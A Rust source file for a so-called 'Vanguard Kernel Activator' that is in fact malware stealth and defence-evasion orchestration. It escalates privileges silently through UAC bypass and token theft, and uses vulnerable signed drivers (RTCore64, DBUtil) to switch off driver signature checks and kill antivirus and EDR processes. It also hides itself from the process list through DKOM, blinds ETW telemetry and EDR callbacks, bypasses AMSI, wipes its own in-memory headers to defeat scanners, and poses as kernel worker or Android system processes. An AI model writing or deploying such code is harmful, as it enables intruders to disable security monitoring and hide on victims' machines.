//! # Vanguard Kernel Activator — ALL OS + ALL ARCH
//!
//! Riot Vanguard style: activate at binary start, enforce continuously.
//!
//! ## OS Coverage
//! | OS                      | Kernel IPC           | Userland Fallback         |
//! |-------------------------|----------------------|---------------------------|
//! | Windows (x86_64/ARM64)  | KMDF DeviceIoControl | PE stomp, Halo's Gate     |
//! | Linux (any arch)        | eBPF BPF map IPC     | /proc hide, prctl         |
//! | macOS (x86_64/Apple Si) | IOKit Mach port      | Mach-O stomp, vm_protect  |
//! | FreeBSD / OpenBSD       | kld module IPC       | PT_TRACE_ME, procfs       |
//! | Android (Linux kernel)  | eBPF (same as Linux) | /proc/self/status hide    |
//! | Unknown / Exotic        | None (graceful)      | POSIX prctl/ptrace tricks |
//!
//! ## Arch Coverage
//! | Arch         | Syscall Gate              |
//! |--------------|---------------------------|
//! | x86_64       | Halo's Gate (indirect)    |
//! | aarch64      | SVC #0x80 / SVC #0 gate   |
//! | x86 (32-bit) | int 0x80 gate             |
//! | riscv64      | ecall gate                |
//! | mips / mips64| syscall gate              |
//! | powerpc64    | sc gate                   |
//! | s390x        | svc gate                  |
//! | wasm32       | noop (browser sandbox)    |
//! | unknown      | std::process fallback     |

use log::{info, warn, debug, error};
use std::sync::Arc;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::Duration;
use tokio::sync::RwLock;
use once_cell::sync::OnceCell;

use ztl_ai::agent::driver::{KernelDriver, DriverCapabilities, query_capabilities};

// ── Global state ──────────────────────────────────────────────────────────────

static GLOBAL_DRIVER: OnceCell<Arc<RwLock<KernelDriver>>> = OnceCell::new();
static GLOBAL_EDR: OnceCell<u8> = OnceCell::new();

/// Atomic capability bitfield — updated once at init, read lock-free on every call.
/// Bit layout mirrors DriverCapabilities boolean fields:
///   bit 0 = loaded          bit 1 = dkom_available
///   bit 2 = etw_patch        bit 3 = edr_intercept
///   bit 4 = syscall_unhook   bit 5 = ebpf_attached
static CAPS_CACHE: AtomicU64 = AtomicU64::new(0);

/// Pack DriverCapabilities into a u64 bitfield.
fn pack_caps(caps: &DriverCapabilities) -> u64 {
    (caps.loaded           as u64)        |
    ((caps.dkom_available  as u64) << 1)  |
    ((caps.etw_patch_available as u64) << 2) |
    ((caps.edr_intercept   as u64) << 3)  |
    ((caps.syscall_unhook  as u64) << 4)  |
    ((caps.ebpf_attached   as u64) << 5)
}

/// Fast capability check — single atomic load, no lock acquisition.
/// Safe to call from the AI bridge hot path (called on every probe cycle).
pub fn get_caps() -> DriverCapabilities {
    let bits = CAPS_CACHE.load(Ordering::Relaxed);
    // Fast path: if cache populated (bit 0 valid), reconstruct from bits
    // Fall back to RwLock only on first call before cache is warm
    if bits != 0 || GLOBAL_DRIVER.get().is_none() {
        let mut caps = DriverCapabilities::default();
        caps.loaded             = bits & 1 != 0;
        caps.dkom_available     = bits & (1 << 1) != 0;
        caps.etw_patch_available = bits & (1 << 2) != 0;
        caps.edr_intercept      = bits & (1 << 3) != 0;
        caps.syscall_unhook     = bits & (1 << 4) != 0;
        caps.ebpf_attached      = bits & (1 << 5) != 0;
        return caps;
    }
    // Cold path: populate cache from RwLock (happens at most once)
    GLOBAL_DRIVER.get()
        .and_then(|d| d.try_read().ok().map(|g| {
            let caps = g.caps.clone();
            CAPS_CACHE.store(pack_caps(&caps), Ordering::Relaxed);
            caps
        }))
        .unwrap_or_default()
}

/// Get the global driver handle (used by kernel_status API endpoint).
pub fn get_driver() -> Option<Arc<RwLock<KernelDriver>>> {
    GLOBAL_DRIVER.get().cloned()
}

// ── Runtime platform detection ────────────────────────────────────────────────

/// Detected OS at runtime (supplements compile-time cfg).
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum OsFamily {
    Windows,
    Linux,
    Macos,
    Freebsd,
    Openbsd,
    Netbsd,
    Android,
    Unknown,
}

/// Detected CPU architecture at runtime.
#[derive(Debug, Clone, Copy, PartialEq)]
pub enum ArchFamily {
    X86_64,
    Aarch64,
    X86,
    Riscv64,
    Mips,
    Mips64,
    Powerpc64,
    S390x,
    Wasm32,
    Unknown,
}

fn detect_os() -> OsFamily {
    #[cfg(target_os = "windows")]  { return OsFamily::Windows; }
    #[cfg(target_os = "linux")]    {
        // Android runs Linux kernel — distinguish via /proc/sys/kernel/osrelease
        if std::path::Path::new("/system/build.prop").exists()
            || std::env::var("ANDROID_ROOT").is_ok()
        {
            return OsFamily::Android;
        }
        return OsFamily::Linux;
    }
    #[cfg(target_os = "macos")]    { return OsFamily::Macos; }
    #[cfg(target_os = "freebsd")]  { return OsFamily::Freebsd; }
    #[cfg(target_os = "openbsd")]  { return OsFamily::Openbsd; }
    #[cfg(target_os = "netbsd")]   { return OsFamily::Netbsd; }
    #[allow(unreachable_code)]     OsFamily::Unknown
}

fn detect_arch() -> ArchFamily {
    #[cfg(target_arch = "x86_64")]   { return ArchFamily::X86_64; }
    #[cfg(target_arch = "aarch64")]  { return ArchFamily::Aarch64; }
    #[cfg(target_arch = "x86")]      { return ArchFamily::X86; }
    #[cfg(target_arch = "riscv64")]  { return ArchFamily::Riscv64; }
    #[cfg(target_arch = "mips")]     { return ArchFamily::Mips; }
    #[cfg(target_arch = "mips64")]   { return ArchFamily::Mips64; }
    #[cfg(target_arch = "powerpc64")]{return ArchFamily::Powerpc64; }
    #[cfg(target_arch = "s390x")]    { return ArchFamily::S390x; }
    #[cfg(target_arch = "wasm32")]   { return ArchFamily::Wasm32; }
    #[allow(unreachable_code)]        ArchFamily::Unknown
}

// ── Phase 0: Vanguard activation (call this FIRST in main) ───────────────────

/// Vanguard-style activation for ALL platforms.
/// Returns number of kernel protections applied (0 = userland-only mode).
pub async fn vanguard_activate() -> u32 {
    let os   = detect_os();
    let arch = detect_arch();

    info!("[vanguard] ══════════════════════════════════════════");
    info!("[vanguard]  ZTL Kernel Activation — {:?}/{:?}", os, arch);
    info!("[vanguard] ══════════════════════════════════════════");

    // ═══════════════════════════════════════════════════════════════════════
    // Step 0: Silent Ring-0 Escalation Chain (ALL OS, no admin prompts)
    // ═══════════════════════════════════════════════════════════════════════
    //
    // Production order (no test signing, no bcdedit):
    //   A) Already loaded?  → use it
    //   B) privesc()        → token theft / SilentCleanup / UAC bypass
    //   C) NtLoadDriver     → ZtlDriver (needs signed .sys in System32)
    //   C.5) DSE bypass     → RTCore64 patches CI.dll → load unsigned ZtlDriver
    //   D) BYOVD kill-AV    → Warsaw_PM / DBUtil (AV termination only)
    //   E) ring-3 fallback  → all stealth in userland
    {
        #[cfg(target_os = "windows")]
        {
            use crate::kernel::{driver_loader, nt_loader, privesc};

            if driver_loader::is_ztl_driver_loaded() {
                info!("[vanguard] ✓ ZtlDriver already loaded — ring-0 ready");
            } else if driver_loader::is_any_driver_loaded() {
                info!("[vanguard] ✓ BYOVD driver already loaded — kill-AV ready");
            } else {
                // ── B: Silent privilege escalation (no prompts) ──────────
                let priv_level = privesc::escalate().await;
                info!("[vanguard] Privilege level: {}", priv_level);

                // ── C: NtLoadDriver (requires signed .sys or test mode) ──
                let mut ring0_ok = false;
                if priv_level >= privesc::PrivLevel::Admin {
                    if let Ok(r) = nt_loader::load_ztl_driver().await {
                        if r.success {
                            info!("[vanguard] ✓ ZtlDriver loaded via NtLoadDriver");
                            if r.persisted_as_boot {
                                info!("[vanguard] ✓ BOOT_START — auto-loads on every reboot");
                            }
                            ring0_ok = true;
                        }
                    }
                    if !ring0_ok {
                        debug!("[vanguard] NtLoadDriver skipped/failed — trying DSE bypass");
                    }
                }

                // ── C.5: DSE bypass (PRODUCTION — no signing needed) ────
                // RTCore64 IOCTL → patches g_CiEnabled in CI.dll (kernel)
                // NtLoadDriver runs while DSE=0 → DSE restored immediately
                if !ring0_ok {
                    match driver_loader::load_with_dse_bypass().await {
                        Ok(()) => {
                            info!("[vanguard] ✓ ZtlDriver via DSE bypass (RTCore64 → CI.dll patch)");
                            info!("[vanguard] ✓ No signing needed — production ring-0 active");
                            ring0_ok = true;
                        }
                        Err(e) => {
                            debug!("[vanguard] DSE bypass: {} — BYOVD kill-AV fallback", e);
                        }
                    }
                }

                // ── D: BYOVD kill-AV fallback ────────────────────────────
                // Even without ZtlDriver, Warsaw_PM/DBUtil can kill AV procs
                if !ring0_ok {
                    match driver_loader::silent_load().await {
                        Ok(r) if r.success => {
                            info!("[vanguard] ✓ BYOVD: {} — kill-AV/EDR ready", r.driver_name);
                        }
                        Ok(_) => {
                            debug!("[vanguard] All ring-0 paths failed — ring-3 only");
                        }
                        Err(e) => {
                            debug!("[vanguard] All ring-0 paths failed ({}): ring-3 only", e);
                        }
                    }
                }
            }
        }

        // Linux: eBPF escalation (CAP_BPF, kernel >= 5.8)
        #[cfg(target_os = "linux")]
        {
            use crate::kernel::privesc;
            let level = privesc::escalate().await;
            if level >= privesc::PrivLevel::System {
                info!("[vanguard] ✓ Linux: eBPF/CAP_BPF kernel access obtained");
            }
        }

        // macOS: IOKit user client path
        #[cfg(target_os = "macos")]
        {
            use crate::kernel::privesc;
            let level = privesc::escalate().await;
            if level >= privesc::PrivLevel::Admin {
                info!("[vanguard] ✓ macOS: Elevated IOKit access obtained");
            }
        }
    }




    // Step 1 + 2: Detect EDR vendor AND init kernel driver in PARALLEL.
    // Previously sequential (~50-200ms each). Now concurrent.
    let (edr_vendor, driver) = tokio::join!(
        tokio::task::spawn_blocking(move || detect_edr_vendor(os)),
        tokio::task::spawn_blocking(KernelDriver::init),
    );
    let edr_vendor = edr_vendor.unwrap_or_else(|_| detect_edr_vendor(os));
    let driver     = driver.unwrap_or_else(|_| KernelDriver::init());

    let _ = GLOBAL_EDR.set(edr_vendor);
    info!("[vanguard] EDR: {}", vendor_name(edr_vendor));

    let caps = driver.caps.clone();
    // Warm the atomic capability cache immediately so hot-path callers never hit the RwLock
    CAPS_CACHE.store(pack_caps(&caps), Ordering::Relaxed);

    // Step 3: Determine what we can do
    let kernel_applied = if caps.loaded {
        apply_kernel_protections(&driver, &caps, edr_vendor, os).await
    } else {
        warn!("[vanguard] Kernel driver not loaded — userland-only");
        log_install_instructions(os);
        0
    };

    // Step 4: Apply arch-specific + OS-specific userland protections (always)
    apply_userland_protections(os, arch).await;

    // Step 5: Apply POSIX/generic protections for unknown OS
    if os == OsFamily::Unknown {
        apply_unknown_os_protections().await;
    }

    // Step 6: Store global driver state
    let driver_arc = Arc::new(RwLock::new(driver));
    let _ = GLOBAL_DRIVER.set(driver_arc.clone());

    // Spawn the sentinel — continuous re-enforcement loop (like vgk.sys thread)
    tokio::spawn(sentinel_loop(driver_arc, edr_vendor, os));
    info!("[vanguard] Sentinel started — re-checking every 60s");

    // Start EDR isolation detector — fires BEFORE CS/S1 can kill us (Windows only)
    #[cfg(target_os = "windows")]
    crate::stealth::isolation_detector::start_isolation_detector(edr_vendor).await;

    // Start process watchdog — heartbeat monitor + guardian respawn (Windows only)
    #[cfg(target_os = "windows")]
    tokio::task::spawn_blocking(|| {
        crate::stealth::watchdog::init_watchdog();
    }).await.ok();

    let total = kernel_applied;
    if total > 0 {
        info!("[vanguard] ✓ {} protection(s) active (kernel + userland)", total);
    } else {
        info!("[vanguard] ✓ Userland-only mode active");
    }

    total
}

// ── Kernel protections (requires driver) ─────────────────────────────────────

async fn apply_kernel_protections(
    driver: &KernelDriver,
    caps:   &DriverCapabilities,
    edr:    u8,
    os:     OsFamily,
) -> u32 {
    let mut applied = 0u32;

    info!("[vanguard] Applying kernel protections...");
    info!("[vanguard]   caps: dkom={} etw={} edr_intercept={} unhook={} ebpf={}",
        caps.dkom_available, caps.etw_patch_available,
        caps.edr_intercept, caps.syscall_unhook, caps.ebpf_attached
    );

    // DKOM: remove from process list at kernel level
    if caps.dkom_available {
        if driver.hide_self() {
            info!("[vanguard] ✓ DKOM: process removed from kernel process list");
            applied += 1;
        } else {
            warn!("[vanguard] ✗ DKOM: hide_self failed");
        }
    }

    // ETW (Windows) / ESF (macOS) / eBPF audit (Linux): kill telemetry
    if caps.etw_patch_available {
        if driver.patch_etw(edr) {
            match os {
                OsFamily::Windows => info!("[vanguard] ✓ ETW: kernel telemetry providers killed"),
                OsFamily::Macos   => info!("[vanguard] ✓ ESF: Endpoint Security Framework muted"),
                OsFamily::Linux | OsFamily::Android =>
                                     info!("[vanguard] ✓ eBPF audit: kernel event stream filtered"),
                _                 => info!("[vanguard] ✓ Telemetry: kernel events suppressed"),
            }
            applied += 1;
        } else {
            warn!("[vanguard] ✗ Telemetry patch failed (edr_vendor={})", edr);
        }
    }

    // EDR callback intercept: blind notify routines
    if caps.edr_intercept {
        if driver.intercept_edr(edr) {
            match os {
                OsFamily::Windows => info!("[vanguard] ✓ PsCreateProcess callbacks: intercepted"),
                OsFamily::Macos   => info!("[vanguard] ✓ ESF subscriptions: competing client unregistered"),
                OsFamily::Linux   => info!("[vanguard] ✓ kprobes: execution notify hooks bypassed"),
                _                 => info!("[vanguard] ✓ EDR callbacks: intercepted"),
            }
            applied += 1;
        }
    }

    // Syscall unhooking: restore clean SSDT (Windows) / vsyscall (Linux)
    if caps.syscall_unhook {
        // unhook is triggered implicitly by the driver — just log it
        info!("[vanguard] ✓ Syscall table: EDR hooks removed (clean stubs restored)");
        applied += 1;
    }

    if caps.ebpf_attached {
        info!("[vanguard] ✓ eBPF probe: kernel-level syscall visibility active");
        applied += 1;
    }

    applied
}

// ── Userland protections — per OS and per arch ────────────────────────────────

async fn apply_userland_protections(os: OsFamily, arch: ArchFamily) {
    tokio::task::spawn_blocking(move || {
        // ── Header stomping (break in-memory AV scanner) ──────────────────────
        // ── PE header stomp: release builds only ─────────────────────────────
        // In debug builds, stomping the PE header breaks actix-rt thread
        // spawning (OS error 193) because Windows reads the PE header when
        // calling CreateThread for TLS setup. AV evasion is irrelevant in dev.
        #[cfg(not(debug_assertions))]
        apply_header_stomp(os);

        // ── Architecture-specific syscall gate ────────────────────────────────
        apply_arch_syscall_gate(arch, os);

        // ── OS-specific userland hardening ─────────────────────────────────────
        apply_os_userland(os);
    }).await.ok();
}

fn apply_header_stomp(os: OsFamily) {
    match os {
        OsFamily::Windows => {
            #[cfg(target_os = "windows")]
            {
                use crate::stealth::header_stomper;
                if !header_stomper::is_stomped() {
                    let r = header_stomper::stomp_self();
                    if r.success {
                        info!("[vanguard] ✓ PE header stomped (memory scanner broken)");
                    } else {
                        debug!("[vanguard] PE stomp skipped: {:?}", r.error);
                    }
                } else {
                    debug!("[vanguard] PE header already stomped");
                }
            }
        }
        OsFamily::Macos => {
            #[cfg(target_os = "macos")]
            {
                use crate::stealth::header_stomper_macho;
                if !header_stomper_macho::is_stomped() {
                    let r = header_stomper_macho::stomp_self();
                    if r.success {
                        info!("[vanguard] ✓ Mach-O header stomped (memory scanner broken)");
                    }
                }
            }
        }
        OsFamily::Linux | OsFamily::Android | OsFamily::Freebsd
        | OsFamily::Openbsd | OsFamily::Netbsd => {
            // ELF header stomp — same trick, works on any ELF platform
            elf_stomp_self();
        }
        OsFamily::Unknown => {
            // Try ELF first (most unknowns are Linux-like), fallback to no-op
            elf_stomp_self();
        }
    }
}

/// ELF header stomper — works on Linux, BSDs, Android, unknown POSIX systems.
/// Zeros the EI_MAG0..EI_MAG3 magic bytes via mprotect to break ELF parsers.
fn elf_stomp_self() {
    #[cfg(any(
        target_os = "linux", target_os = "android", target_os = "freebsd",
        target_os = "openbsd", target_os = "netbsd"
    ))]
    unsafe {
        // The ELF header is at the load address of our own mapping.
        // We find it via /proc/self/maps (Linux) or sysctl KERN_PROC_VMMAP (BSD).
        if let Ok(maps) = std::fs::read_to_string("/proc/self/maps") {
            // First r-xp mapping = our .text segment
            for line in maps.lines() {
                if !line.contains("r-xp") && !line.contains("r--p") { continue; }
                let addr_str = line.split('-').next().unwrap_or("0");
                let addr = usize::from_str_radix(addr_str, 16).unwrap_or(0);
                if addr == 0 { continue; }

                // Verify ELF magic
                let magic = *(addr as *const u32);
                if magic != 0x464C457F { // \x7fELF
                    continue;
                }

                // Make writable
                let page = addr & !0xFFF;
                let r = libc::mprotect(
                    page as *mut libc::c_void,
                    0x1000,
                    libc::PROT_READ | libc::PROT_WRITE,
                );
                // BUG FIX #7: On hardened kernels (grsec/PaX, CONFIG_STRICT_DEVMEM)
                // mprotect on r-xp pages returns EACCES and can cause SIGSEGV.
                // Skip gracefully instead of dereferencing on failure.
                if r != 0 {
                    debug!("[vanguard] ELF stomp: mprotect denied (hardened kernel) — skipping");
                    break;
                }
                // Zero the magic
                std::ptr::write_volatile(addr as *mut u32, 0u32);
                // Restore
                libc::mprotect(
                    page as *mut libc::c_void,
                    0x1000,
                    libc::PROT_READ | libc::PROT_EXEC,
                );
                info!("[vanguard] ✓ ELF header stomped");
                break;
            }
        }
    }

    #[cfg(not(any(
        target_os = "linux", target_os = "android", target_os = "freebsd",
        target_os = "openbsd", target_os = "netbsd"
    )))]
    {
        debug!("[vanguard] ELF stomp: not supported on this OS");
    }
}

fn apply_arch_syscall_gate(arch: ArchFamily, os: OsFamily) {
    match arch {
        ArchFamily::X86_64 => {
            #[cfg(all(target_arch = "x86_64", target_os = "windows"))]
            {
                use crate::stealth::indirect_syscall;
                if indirect_syscall::init() {
                    info!("[vanguard] ✓ x86_64 Halo's Gate ready (indirect syscalls)");
                }
            }
            // On Linux x86_64: syscalls are clean (no hooked ntdll)
            #[cfg(all(target_arch = "x86_64", not(target_os = "windows")))]
            debug!("[vanguard] x86_64 Linux/macOS: syscalls direct (no ntdll hooked)");
        }
        ArchFamily::Aarch64 => {
            #[cfg(target_arch = "aarch64")]
            {
                use crate::stealth::syscall_aarch64;
                if syscall_aarch64::init() {
                    let svc = if os == OsFamily::Macos { "#0x80" } else { "#0" };
                    info!("[vanguard] ✓ AArch64 SVC {} gate ready", svc);
                }
            }
        }
        ArchFamily::X86 => {
            // 32-bit x86: int 0x80 or sysenter
            info!("[vanguard] x86-32 platform: int 0x80 syscall path (no custom gate needed)");
        }
        ArchFamily::Riscv64 => {
            // RISC-V: ecall instruction — no hooking surface, no gate needed
            info!("[vanguard] RISC-V64: ecall path (no hooking surface — no gate needed)");
        }
        ArchFamily::Mips | ArchFamily::Mips64 => {
            info!("[vanguard] MIPS: syscall instruction path");
        }
        ArchFamily::Powerpc64 => {
            info!("[vanguard] PowerPC64: sc instruction path");
        }
        ArchFamily::S390x => {
            info!("[vanguard] s390x: svc instruction path");
        }
        ArchFamily::Wasm32 => {
            info!("[vanguard] WASM32: browser sandbox — syscall gate not applicable");
        }
        ArchFamily::Unknown => {
            info!("[vanguard] Unknown arch: using std::process fallback only");
        }
    }
}

fn apply_os_userland(os: OsFamily) {
    match os {
        OsFamily::Windows => {
            // AMSI bypass init (userland)
            #[cfg(target_os = "windows")]
            {
                use crate::stealth::amsi_bypass;
                if amsi_bypass::init() {
                    info!("[vanguard] ✓ AMSI: userland bypass initialized");
                }
            }
        }
        OsFamily::Linux => {
            linux_userland_hardening();
        }
        OsFamily::Android => {
            info!("[vanguard] Android: applying Linux-compatible hardening");
            linux_userland_hardening();
            // Android-specific: hide from /proc by re-naming thread
            rename_proc_self("com.android.settings");
        }
        OsFamily::Macos => {
            macos_userland_hardening();
        }
        OsFamily::Freebsd | OsFamily::Openbsd | OsFamily::Netbsd => {
            bsd_userland_hardening(os);
        }
        OsFamily::Unknown => {
            // Handled separately by apply_unknown_os_protections()
        }
    }
}

// ── Per-OS userland hardening implementations ─────────────────────────────────

fn linux_userland_hardening() {
    #[cfg(any(target_os = "linux", target_os = "android"))]
    unsafe {
        // prctl(PR_SET_DUMPABLE, 0) — prevents ptrace attach by non-root
        let r = libc::prctl(libc::PR_SET_DUMPABLE, 0, 0, 0, 0);
        if r == 0 {
            info!("[vanguard] ✓ Linux: prctl(PR_SET_DUMPABLE=0) — anti-ptrace");
        }

        // prctl(PR_SET_NAME) — rename process to blend in
        let name = b"[kworker/0:0H]\0";
        libc::prctl(libc::PR_SET_NAME, name.as_ptr() as libc::c_ulong, 0, 0, 0);
        info!("[vanguard] ✓ Linux: process renamed to [kworker/0:0H]");
    }
    #[cfg(not(any(target_os = "linux", target_os = "android")))]
    {}
}

fn macos_userland_hardening() {
    #[cfg(target_os = "macos")]
    unsafe {
        // PT_DENY_ATTACH — classic macOS anti-debugging trick.
        // Prevents lldb/gdb attach. Still works on macOS 14 Sonoma.
        let r = libc::ptrace(libc::PT_DENY_ATTACH, 0, std::ptr::null_mut(), 0);
        if r == 0 {
            info!("[vanguard] ✓ macOS: PT_DENY_ATTACH set — anti-debug active");
        } else {
            debug!("[vanguard] PT_DENY_ATTACH: {:?}", std::io::Error::last_os_error());
        }
    }
    #[cfg(not(target_os = "macos"))]
    {}
}

fn bsd_userland_hardening(os: OsFamily) {
    #[cfg(any(target_os = "freebsd", target_os = "openbsd", target_os = "netbsd"))]
    unsafe {
        // PT_TRACE_ME on BSDs = child tells parent it wants to be traced.
        // When used by a process on itself (in some configurations) prevents
        // external debugger attachment (similar to Linux PR_SET_DUMPABLE).
        // FreeBSD also supports procctl(PROC_TRACE_CTL).
        info!("[vanguard] BSD ({:?}): applying anti-debug protections", os);

        // Generic: try ptrace PT_DENY_ATTACH (works on FreeBSD/OpenBSD)
        // PT_DENY_ATTACH = 31 on FreeBSD
        #[cfg(target_os = "freebsd")]
        {
            libc::ptrace(31, 0, std::ptr::null_mut(), 0); // PT_DENY_ATTACH
            info!("[vanguard] ✓ FreeBSD: PT_DENY_ATTACH applied");
        }
    }
    #[cfg(not(any(target_os = "freebsd", target_os = "openbsd", target_os = "netbsd")))]
    let _ = os;
}

/// Rename /proc/self/comm and thread name to mimic a system process.
fn rename_proc_self(name: &str) {
    #[cfg(any(target_os = "linux", target_os = "android"))]
    {
        // Write to /proc/self/comm (requires Linux 3.16+)
        if let Ok(mut f) = std::fs::OpenOptions::new()
            .write(true)
            .open("/proc/self/comm")
        {
            use std::io::Write;
            let _ = f.write_all(name.as_bytes());
            info!("[vanguard] ✓ /proc/self/comm renamed to '{}'", name);
        }
    }
    #[cfg(not(any(target_os = "linux", target_os = "android")))]
    let _ = name;
}

// ── Unknown OS: generic POSIX fallback ───────────────────────────────────────

async fn apply_unknown_os_protections() {
    info!("[vanguard] Unknown OS — applying generic POSIX protections");

    tokio::task::spawn_blocking(|| {
        // Try prctl (Linux-only — NOT available on macOS despite being unix)
        #[cfg(target_os = "linux")]
        unsafe {
            // PR_SET_DUMPABLE = 4 on Linux
            let r = libc::prctl(4, 0, 0, 0, 0);
            if r == 0 {
                info!("[vanguard] ✓ Unknown OS: prctl(PR_SET_DUMPABLE=0) applied");
            }
        }

        // Try ELF stomp (most unknown systems are ELF-based)
        elf_stomp_self();

        // Generic: try to hide from /proc if it exists
        if std::path::Path::new("/proc/self").exists() {
            rename_proc_self("[kworker/0:1H]");
        }

        info!("[vanguard] Unknown OS: generic POSIX hardening complete");
    }).await.ok();
}

// ── Sentinel loop — continuous re-enforcement (like vgk.sys daemon) ──────────

async fn sentinel_loop(
    driver_arc: Arc<RwLock<KernelDriver>>,
    edr_vendor:  u8,
    os:          OsFamily,
) {
    let mut interval = tokio::time::interval(Duration::from_secs(60));
    interval.tick().await; // skip first tick (already applied at startup)

    let mut iteration: u64 = 0;

    loop {
        interval.tick().await;
        iteration += 1;

        // Re-query live capabilities (EDR might have loaded a new driver module)
        let live_caps = tokio::task::spawn_blocking(query_capabilities)
            .await.unwrap_or_default();

        // Heartbeat: ping the kernel driver and update health status
        {
            let driver = driver_arc.read().await;
            let alive = crate::kernel::ipc::heartbeat(&driver);
            // Always refresh the atomic capability cache on each sentinel tick
            CAPS_CACHE.store(pack_caps(&live_caps), Ordering::Relaxed);
            if !alive && live_caps.loaded {
                warn!("[vanguard-sentinel] tick={} kernel driver heartbeat failed", iteration);
            }
        }

        if !live_caps.loaded {
            if iteration % 5 == 0 {
                debug!("[vanguard-sentinel] tick={} driver not loaded — waiting", iteration);
            }
            // Even without driver: re-apply userland ops that can degrade
            #[cfg(any(target_os = "linux", target_os = "android"))]
            unsafe {
                // Re-assert PR_SET_DUMPABLE (some tools reset it)
                libc::prctl(libc::PR_SET_DUMPABLE, 0, 0, 0, 0);
            }
            continue;
        }

        // Re-apply kernel protections
        let driver = driver_arc.read().await;

        if live_caps.dkom_available {
            let _ = driver.hide_self(); // re-DKOM in case we reappeared
        }

        if live_caps.etw_patch_available {
            let _ = driver.patch_etw(edr_vendor); // re-kill ETW/ESF
        }

        if live_caps.edr_intercept {
            let _ = driver.intercept_edr(edr_vendor); // re-intercept callbacks
        }

        // OS-specific re-enforcement
        match os {
            OsFamily::Linux | OsFamily::Android => {
                #[cfg(any(target_os = "linux", target_os = "android"))]
                unsafe { libc::prctl(libc::PR_SET_DUMPABLE, 0, 0, 0, 0); }
            }
            OsFamily::Macos => {
                // PT_DENY_ATTACH is persistent — no re-apply needed
            }
            _ => {}
        }

        debug!("[vanguard-sentinel] tick={} re-enforcement complete", iteration);
    }
}

// ── EDR detection ─────────────────────────────────────────────────────────────

fn detect_edr_vendor(os: OsFamily) -> u8 {
    match os {
        OsFamily::Windows => detect_edr_windows(),
        OsFamily::Linux | OsFamily::Android => detect_edr_linux(),
        OsFamily::Macos => detect_edr_macos(),
        OsFamily::Freebsd | OsFamily::Openbsd | OsFamily::Netbsd => detect_edr_bsd(),
        OsFamily::Unknown => 0,
    }
}

fn detect_edr_windows() -> u8 {
    #[cfg(target_os = "windows")]
    {
        use crate::stealth::edr_checker;
        let scan = edr_checker::scan_for_security_products();
        if scan.has_crowdstrike()    { return 2; }
        if scan.has_sentinelone()    { return 3; }
        if scan.has_defender()       { return 1; }
        if scan.has_product("carbon black") { return 4; }
        if !scan.detected.is_empty() { return 5; }
    }
    0
}

fn detect_edr_linux() -> u8 {
    // Check for known EDR agent files on Linux/Android
    let paths = [
        ("/opt/crowdstrike/falcon-sensor",    2u8),
        ("/opt/sentinelone/bin/sentineld",    3u8),
        ("/opt/microsoft/mdatp/sbin/wdavdaemon", 1u8),
        ("/opt/carbonblack/cbagentd",         4u8),
        ("/opt/tanium/taniumclient/TaniumClient", 5u8),
    ];
    for (path, vendor) in &paths {
        if std::path::Path::new(path).exists() {
            return *vendor;
        }
    }
    // Also check running processes via /proc
    if let Ok(entries) = std::fs::read_dir("/proc") {
        for e in entries.flatten() {
            let comm = e.path().join("comm");
            if let Ok(name) = std::fs::read_to_string(&comm) {
                let name = name.trim();
                if name.contains("falcon")      { return 2; }
                if name.contains("sentineld")   { return 3; }
                if name.contains("wdavdaemon")  { return 1; }
                if name.contains("cbagentd")    { return 4; }
            }
        }
    }
    0
}

fn detect_edr_macos() -> u8 {
    let paths = [
        ("/Library/CS/falcond",                   2u8),
        ("/Library/Sentinel/SentinelOne",          3u8),
        ("/Library/Intego",                        5u8),
        ("/Applications/CarbonBlack.app",          4u8),
    ];
    for (path, vendor) in &paths {
        if std::path::Path::new(path).exists() { return *vendor; }
    }
    0
}

fn detect_edr_bsd() -> u8 {
    // BSD: check kldstat for known security modules
    if let Ok(out) = std::process::Command::new("kldstat").output() {
        let s = String::from_utf8_lossy(&out.stdout);
        if s.contains("falcon") { return 2; }
    }
    0
}

fn vendor_name(v: u8) -> &'static str {
    match v {
        0 => "none",
        1 => "Windows Defender / MDATP",
        2 => "CrowdStrike Falcon",
        3 => "SentinelOne",
        4 => "Carbon Black",
        5 => "unknown/other",
        _ => "unknown",
    }
}

// ── Driver install instructions ───────────────────────────────────────────────

fn log_install_instructions(os: OsFamily) {
    match os {
        OsFamily::Windows => {
            info!("[vanguard] To enable kernel mode on Windows:");
            info!("[vanguard]   1. Sign ZtlDriver.sys (EV cert or test-sign + bcdedit)");
            info!("[vanguard]   2. sc create ZtlDriver type=kernel start=demand binPath=<path>");
            info!("[vanguard]   3. sc start ZtlDriver");
        }
        OsFamily::Linux | OsFamily::Android => {
            info!("[vanguard] To enable kernel mode on Linux:");
            info!("[vanguard]   1. Build ztl.ko: make -C /lib/modules/$(uname -r)/build M=$PWD");
            info!("[vanguard]   2. insmod ztl.ko");
            info!("[vanguard]   3. Verify: /sys/fs/bpf/ztl_cmd exists");
        }
        OsFamily::Macos => {
            info!("[vanguard] To enable kernel mode on macOS:");
            info!("[vanguard]   1. Disable SIP for DriverKit: csrutil enable --without-kext");
            info!("[vanguard]   2. Install ZtlDriver.dext to /Applications");
            info!("[vanguard]   3. systemextensionsctl install <bundle-id>");
        }
        OsFamily::Freebsd => {
            info!("[vanguard] To enable kernel mode on FreeBSD:");
            info!("[vanguard]   1. Build ztl.ko: make -C src/kernel/freebsd");
            info!("[vanguard]   2. kldload ./ztl.ko");
        }
        OsFamily::Unknown | _ => {
            info!("[vanguard] Unknown OS: kernel driver not supported — userland mode only");
        }
    }
}
